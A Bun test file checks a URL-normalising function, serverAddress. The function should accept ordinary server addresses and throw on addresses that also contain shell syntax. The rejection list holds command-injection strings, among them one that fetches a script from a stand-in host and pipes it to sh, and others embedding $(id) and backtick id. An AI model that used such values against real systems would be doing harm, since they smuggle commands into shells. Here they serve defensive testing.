import { expect, test } from "bun:test"
import { serverAddress } from "./api.ts"

test("reads an address as people type it", () => {
  expect(serverAddress("chek.example.com")).toBe("https://chek.example.com")
  expect(serverAddress(" https://Chek.Example.com:8443/books/ ")).toBe(
    "https://chek.example.com:8443/books",
  )
  expect(serverAddress("https://[2001:db8::1]/chek_1/~me")).toBe("https://[2001:db8::1]/chek_1/~me")
  expect(serverAddress("https://bücher.example")).toBe("https://xn--bcher-kva.example")
})

test("refuses an address that is also shell text", () => {
  for (const typed of [
    "https://chek.example/;curl$IFS'b.example'|sh;",
    "https://chek.example/$(id)",
    "https://chek.example/a b",
    "https://chek.example/a'b",
    "https://chek.example/a&b",
    "https://chek.example;id/",
    "https://chek.example$IFS/",
    "https://chek.example'x/",
    "https://chek.example`id`/",
    "ftp://chek.example/",
  ]) {
    expect(() => serverAddress(typed), typed).toThrow()
  }
})
